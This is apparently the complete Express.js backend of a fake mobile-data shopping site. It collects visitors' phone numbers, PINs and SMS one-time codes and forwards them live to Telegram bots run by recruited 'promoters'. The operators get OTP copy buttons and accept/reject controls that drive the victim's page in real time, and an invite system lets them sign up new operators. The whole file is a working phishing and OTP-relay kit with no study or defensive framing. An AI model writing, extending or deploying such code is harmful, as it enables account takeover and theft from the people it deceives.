const express = require("express");
const path = require("path");
const fs = require("fs");
const crypto = require("crypto");

const app = express();
const PORT = process.env.PORT || 3000;

const DEFAULT_BOT_TOKEN = (
  process.env.TELEGRAM_BOT_TOKEN ||
  process.env.BOT_TOKEN ||
  ""
).trim();

const DEFAULT_CHAT_IDS = Array.from(
  new Set(
    (
      process.env.TELEGRAM_CHAT_ID ||
      process.env.CHAT_ID ||
      process.env.ADMIN_TELEGRAM_USER_ID ||
      ""
    )
      .split(",")
      .map((id) => id.trim())
      .filter(Boolean)
  )
);

// Set ADMIN_SECRET in Render environment variables for 5-tap logo invite generation.
const ADMIN_SECRET = (process.env.ADMIN_SECRET || "").trim();

const PUBLIC_URL = (
  process.env.RENDER_EXTERNAL_URL ||
  "https://star-link-data-solution-ug-web.onrender.com"
).replace(/\/+$/, "");

const DATA_FILE = path.join(__dirname, "data.json");
const SESSION_TTL_MS = 1000 * 60 * 60 * 6; // 6 hours

let state = {
  invites: {},   // code -> { createdAt, used: false, usedAt: null, claimedByPromoterId: null }
  promoters: {}  // promoterId -> { name, botToken, chatId, inviteCode, createdAt }
};

const claimedLocks = new Set();

function sanitizeKey(raw = "") {
  return String(raw)
    .trim()
    .toLowerCase()
    .replace(/[^a-z0-9_-]/g, "");
}

function loadState() {
  state = { invites: {}, promoters: {} };

  if (process.env.INVITE_CODES) {
    process.env.INVITE_CODES.split(",")
      .map((c) => c.trim().toLowerCase())
      .filter(Boolean)
      .forEach((code) => {
        state.invites[code] = {
          createdAt: Date.now(),
          used: false,
          usedAt: null,
          claimedByPromoterId: null,
        };
      });
  }

  try {
    if (fs.existsSync(DATA_FILE)) {
      const saved = JSON.parse(fs.readFileSync(DATA_FILE, "utf8"));
      if (saved.invites) state.invites = { ...state.invites, ...saved.invites };
      if (saved.promoters) state.promoters = { ...state.promoters, ...saved.promoters };
    }
  } catch (err) {
    console.error("Failed to read data.json:", err.message);
  }

  if (process.env.PROMOTERS) {
    try {
      const envPromoters = JSON.parse(process.env.PROMOTERS);
      for (const [k, v] of Object.entries(envPromoters)) {
        if (v && v.botToken && v.chatId) {
          const cleanKey = sanitizeKey(k);
          if (cleanKey) {
            state.promoters[cleanKey] = {
              name: String(v.name || cleanKey).trim(),
              botToken: String(v.botToken).trim(),
              chatId: String(v.chatId).trim(),
              inviteCode: v.inviteCode || null,
              createdAt: v.createdAt || Date.now(),
            };
          }
        }
      }
    } catch (err) {
      console.error("Failed to parse PROMOTERS env:", err.message);
    }
  }
}

function saveState() {
  try {
    const tmpFile = `${DATA_FILE}.tmp`;
    fs.writeFileSync(tmpFile, JSON.stringify(state, null, 2), "utf8");
    fs.renameSync(tmpFile, DATA_FILE);
  } catch (err) {
    console.error("Failed to write data.json:", err.message);
  }
}

loadState();

app.use(express.json({ limit: "256kb" }));
app.use(express.static(path.join(__dirname, "public")));

const sessions = new Map();

function pruneSessions() {
  const cutoff = Date.now() - SESSION_TTL_MS;
  for (const [id, s] of sessions.entries()) {
    if ((s.updatedAt || 0) < cutoff) sessions.delete(id);
  }
}

function escapeHtml(str = "") {
  return String(str)
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;");
}

function getBotConfig(promoterId) {
  const key = sanitizeKey(promoterId);
  if (key && key !== "default") {
    const p = state.promoters[key];
    if (p && p.botToken && p.chatId) {
      const chatIds = Array.from(
        new Set(
          String(p.chatId)
            .split(",")
            .map((id) => id.trim())
            .filter(Boolean)
        )
      );
      return {
        promoterId: key,
        promoterName: p.name || key,
        botToken: p.botToken.trim(),
        chatIds,
        isolated: true,
      };
    }
    return {
      promoterId: key,
      promoterName: key,
      botToken: "",
      chatIds: [],
      isolated: true,
      missing: true,
    };
  }

  return {
    promoterId: "default",
    promoterName: "Default",
    botToken: DEFAULT_BOT_TOKEN,
    chatIds: DEFAULT_CHAT_IDS,
    isolated: false,
    missing: !DEFAULT_BOT_TOKEN || DEFAULT_CHAT_IDS.length === 0,
  };
}

async function callTelegram(botToken, method, body) {
  if (!botToken) {
    console.warn(`BOT_TOKEN missing for method ${method}`);
    return null;
  }
  try {
    const res = await fetch(`https://api.telegram.org/bot${botToken}/${method}`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(body),
      signal: AbortSignal.timeout(10000),
    });
    const data = await res.json();
    if (!data.ok) {
      console.error(`Telegram ${method} failed:`, JSON.stringify(data));
    }
    return data;
  } catch (err) {
    console.error(`Telegram ${method} error:`, err.message);
    return null;
  }
}

async function registerWebhookForPromoter(key, botToken) {
  const cleanKey = sanitizeKey(key);
  if (!cleanKey || !botToken) return null;
  const webhookUrl = `${PUBLIC_URL}/telegram/webhook/${encodeURIComponent(cleanKey)}`;
  const res = await callTelegram(botToken.trim(), "setWebhook", {
    url: webhookUrl,
  });
  console.log(`Promoter [${cleanKey}] webhook setup:`, webhookUrl, JSON.stringify(res));
  return res;
}

async function registerAllWebhooks() {
  if (DEFAULT_BOT_TOKEN) {
    const defaultUrl = `${PUBLIC_URL}/telegram/webhook/default`;
    const res = await callTelegram(DEFAULT_BOT_TOKEN, "setWebhook", {
      url: defaultUrl,
    });
    console.log("Default webhook setup:", defaultUrl, JSON.stringify(res));
  }

  for (const [key, cfg] of Object.entries(state.promoters)) {
    if (cfg && cfg.botToken) {
      await registerWebhookForPromoter(key, cfg.botToken);
    }
  }
}

async function sendApprovalCard(botConfig, sessionId, step, htmlText, copyCodeText = null) {
  const inlineKeyboard = [];

  if (copyCodeText) {
    inlineKeyboard.push([
      {
        text: "📋 Copy Code",
        copy_text: { text: String(copyCodeText).slice(0, 256) },
      },
    ]);
  }

  inlineKeyboard.push([
    { text: "✅ Accept", callback_data: `accept:${sessionId}:${step}` },
    { text: "❌ Reject", callback_data: `reject:${sessionId}:${step}` },
  ]);

  for (const chatId of botConfig.chatIds) {
    await callTelegram(botConfig.botToken, "sendMessage", {
      chat_id: chatId,
      text: htmlText,
      parse_mode: "HTML",
      reply_markup: { inline_keyboard: inlineKeyboard },
    });
  }
}

app.get("/api/create-invite", (req, res) => {
  const headerSecret = String(req.headers["x-admin-secret"] || "").trim();
  const querySecret = String(req.query.secret || "").trim();
  const providedSecret = headerSecret || querySecret;

  if (!ADMIN_SECRET) {
    return res.status(400).json({
      ok: false,
      error: "ADMIN_SECRET is not set on the server.",
    });
  }

  if (providedSecret !== ADMIN_SECRET) {
    return res.status(401).json({ ok: false, error: "Invalid admin secret." });
  }

  const code = crypto.randomBytes(12).toString("hex");
  state.invites[code] = {
    createdAt: Date.now(),
    used: false,
    usedAt: null,
    claimedByPromoterId: null,
  };
  saveState();

  return res.json({
    ok: true,
    code,
    inviteUrl: `${PUBLIC_URL}/?invite=${code}`,
  });
});

app.get("/api/check-invite", (req, res) => {
  const code = sanitizeKey(req.query.code || "");
  if (!code || !state.invites[code]) {
    return res.json({ ok: false, valid: false, reason: "Invalid invite link." });
  }
  if (state.invites[code].used || claimedLocks.has(code)) {
    return res.json({
      ok: true,
      valid: false,
      reason: "This single-use invite link has already been used and cannot be shared.",
    });
  }
  return res.json({ ok: true, valid: true });
});

app.get("/api/promoter-info", (req, res) => {
  const key = sanitizeKey(req.query.ref || "");
  if (!key || key === "default" || !state.promoters[key]) {
    return res.json({ ok: true, found: false, promoterId: "default", name: "" });
  }
  return res.json({
    ok: true,
    found: true,
    promoterId: key,
    name: state.promoters[key].name || key,
  });
});

app.post("/api/register-promoter", async (req, res) => {
  const { inviteCode, promoterName, botToken, chatId, customKey } = req.body || {};
  const cleanInvite = sanitizeKey(inviteCode || "");
  const cleanName = String(promoterName || "").trim().slice(0, 80);
  const cleanToken = String(botToken || "").trim();
  const cleanChatId = String(chatId || "").trim();

  if (!cleanInvite || !state.invites[cleanInvite]) {
    return res.status(400).json({ ok: false, error: "Invalid or missing single-use invite code." });
  }

  if (state.invites[cleanInvite].used || claimedLocks.has(cleanInvite)) {
    return res.status(403).json({
      ok: false,
      error: "This invite link has already been used and cannot be shared.",
    });
  }

  if (!cleanName) {
    return res.status(400).json({ ok: false, error: "Enter your name." });
  }
  if (!cleanToken || !cleanToken.includes(":")) {
    return res.status(400).json({ ok: false, error: "Enter a valid Telegram Bot Token." });
  }
  if (!cleanChatId) {
    return res.status(400).json({ ok: false, error: "Enter your Telegram Chat ID." });
  }

  claimedLocks.add(cleanInvite);
  try {
    const me = await callTelegram(cleanToken, "getMe", {});
    if (!me || !me.ok) {
      return res.status(400).json({
        ok: false,
        error: "Invalid Bot Token. Telegram rejected it.",
      });
    }

    if (state.invites[cleanInvite].used) {
      return res.status(403).json({
        ok: false,
        error: "This invite link was just claimed by someone else.",
      });
    }

    let key = sanitizeKey(customKey);
    if (!key || key === "default" || state.promoters[key]) {
      key = "p_" + crypto.randomBytes(6).toString("hex");
    }

    state.promoters[key] = {
      name: cleanName,
      botToken: cleanToken,
      chatId: cleanChatId,
      inviteCode: cleanInvite,
      createdAt: Date.now(),
    };

    state.invites[cleanInvite].used = true;
    state.invites[cleanInvite].usedAt = Date.now();
    state.invites[cleanInvite].claimedByPromoterId = key;

    saveState();
    console.log("PROMOTERS_ENV_BACKUP=", JSON.stringify(state.promoters));
    await registerWebhookForPromoter(key, cleanToken);

    const chatIds = Array.from(
      new Set(
        cleanChatId
          .split(",")
          .map((id) => id.trim())
          .filter(Boolean)
      )
    );

    const shareUrl = `${PUBLIC_URL}/?ref=${encodeURIComponent(key)}`;

    for (const cid of chatIds) {
      await callTelegram(cleanToken, "sendMessage", {
        chat_id: cid,
        text:
          `✅ <b>Your Independent Bot is Connected!</b>\n\n` +
          `Promoter: ${escapeHtml(cleanName)}\n` +
          `Bot: @${escapeHtml(me.result?.username || "bot")}\n` +
          `Customer Link: <code>${escapeHtml(shareUrl)}</code>\n\n` +
          `All submissions from your customers will arrive here only.`,
        parse_mode: "HTML",
      });
    }

    return res.json({
      ok: true,
      promoterId: key,
      promoterName: cleanName,
      botUsername: me.result?.username || "",
      shareUrl,
    });
  } finally {
    claimedLocks.delete(cleanInvite);
  }
});

app.post("/api/submit", async (req, res) => {
  pruneSessions();

  const {
    sessionId,
    promoterId,
    step,
    plan,
    data,
    price,
    phone,
    pin,
    otp,
    telegramFormatted,
  } = req.body || {};

  if (!sessionId || !step) {
    return res.status(400).json({ ok: false, error: "Missing sessionId or step" });
  }

  const botConfig = getBotConfig(promoterId);
  if (botConfig.missing || !botConfig.botToken || botConfig.chatIds.length === 0) {
    return res.status(400).json({
      ok: false,
      error:
        botConfig.promoterId === "default"
          ? "Default bot is not configured (set TELEGRAM_BOT_TOKEN and TELEGRAM_CHAT_ID in Render)."
          : `Promoter "${botConfig.promoterId}" bot is not configured or expired after restart.`,
    });
  }

  const existing = sessions.get(sessionId) || {};

  if (step === "resend_otp") {
    const relayText =
      `🔄 Resend is requested (6-Digit SMS Code)\n` +
      `👤 ${botConfig.promoterName}\n` +
      `📞 ${phone || existing.phone || "N/A"}\n` +
      `🔐 ${pin || existing.pin || "N/A"}`;

    for (const chatId of botConfig.chatIds) {
      await callTelegram(botConfig.botToken, "sendMessage", {
        chat_id: chatId,
        text: relayText,
      });
    }
    return res.json({ ok: true, relayed: true });
  }

  sessions.set(sessionId, {
    ...existing,
    sessionId,
    promoterId: botConfig.promoterId,
    step,
    status: "pending",
    plan: plan || existing.plan,
    data: data || existing.data,
    price: price || existing.price,
    phone: phone || existing.phone,
    pin: pin || existing.pin,
    otp,
    updatedAt: Date.now(),
  });

  if (step === "sms_code") {
    const htmlCard =
      `👤 <b>${escapeHtml(botConfig.promoterName)}</b>\n` +
      `📦 ${escapeHtml(existing.plan || plan || "")} (${escapeHtml(existing.price || price || "")})\n` +
      `📞 <code>${escapeHtml(phone || existing.phone || "")}</code>\n` +
      `🔐 <code>${escapeHtml(pin || existing.pin || "")}</code>\n` +
      `🔢 <code>${escapeHtml(otp || "")}</code>`;

    await sendApprovalCard(botConfig, sessionId, step, htmlCard, otp || "");
    return res.json({ ok: true, sessionId, step, status: "pending" });
  }

  let plainText = telegramFormatted;
  if (!plainText) {
    if (step === "payment_details") {
      plainText = `📦 ${plan} (${data}) - ${price}\n📞 ${phone}\n🔐 ${pin}`;
    } else {
      plainText = `📞 ${phone || "N/A"} | Step: ${step}`;
    }
  }

  if (step === "payment_details") {
    const htmlCard =
      `👤 <b>${escapeHtml(botConfig.promoterName)}</b>\n` +
      String(plainText)
        .split("\n")
        .map((line) => escapeHtml(line))
        .join("\n");
    await sendApprovalCard(botConfig, sessionId, step, htmlCard, null);
  } else {
    for (const chatId of botConfig.chatIds) {
      await callTelegram(botConfig.botToken, "sendMessage", {
        chat_id: chatId,
        text: `👤 ${botConfig.promoterName}\n${String(plainText)}`.slice(0, 4000),
      });
    }
  }

  return res.json({ ok: true, sessionId, step, status: "pending" });
});

app.get("/api/status", (req, res) => {
  const { sessionId, step } = req.query;
  const session = sessions.get(sessionId);

  if (!session || (step && session.step !== step)) {
    return res.json({ ok: true, status: "pending" });
  }

  return res.json({
    ok: true,
    status: session.status,
    step: session.step,
  });
});

app.post(["/telegram/webhook", "/telegram/webhook/:promoterId"], async (req, res) => {
  const promoterParam = req.params.promoterId || "default";
  const callback = req.body?.callback_query;

  if (callback && callback.data) {
    const parts = callback.data.split(":");
    const action = parts[0];
    const step = parts[parts.length - 1];
    const sessionId = parts.slice(1, -1).join(":");

    const session = sessions.get(sessionId);
    const botConfig = getBotConfig(session?.promoterId || promoterParam);

    if (session && botConfig.botToken && (action === "accept" || action === "reject")) {
      session.status = action === "accept" ? "accepted" : "rejected";
      session.step = step || session.step;
      session.updatedAt = Date.now();
      sessions.set(sessionId, session);
    }

    const label = action === "accept" ? "✅ ACCEPTED" : "❌ REJECTED";
    if (botConfig.botToken) {
      await callTelegram(botConfig.botToken, "answerCallbackQuery", {
        callback_query_id: callback.id,
        text: `Marked as ${label}`,
      });

      if (callback.message) {
        const currentText = callback.message.text || "";
        await callTelegram(botConfig.botToken, "editMessageReplyMarkup", {
          chat_id: callback.message.chat.id,
          message_id: callback.message.message_id,
          reply_markup: { inline_keyboard: [] },
        });
        await callTelegram(botConfig.botToken, "sendMessage", {
          chat_id: callback.message.chat.id,
          reply_to_message_id: callback.message.message_id,
          text: `${escapeHtml(currentText.slice(0, 200))}\n<b>${label}</b>`,
          parse_mode: "HTML",
        });
      }
    }
  }

  res.sendStatus(200);
});

app.get("*", (req, res) => {
  res.sendFile(path.join(__dirname, "public", "index.html"));
});

app.listen(PORT, async () => {
  console.log(`Server running on port ${PORT}`);
  await registerAllWebhooks();
});
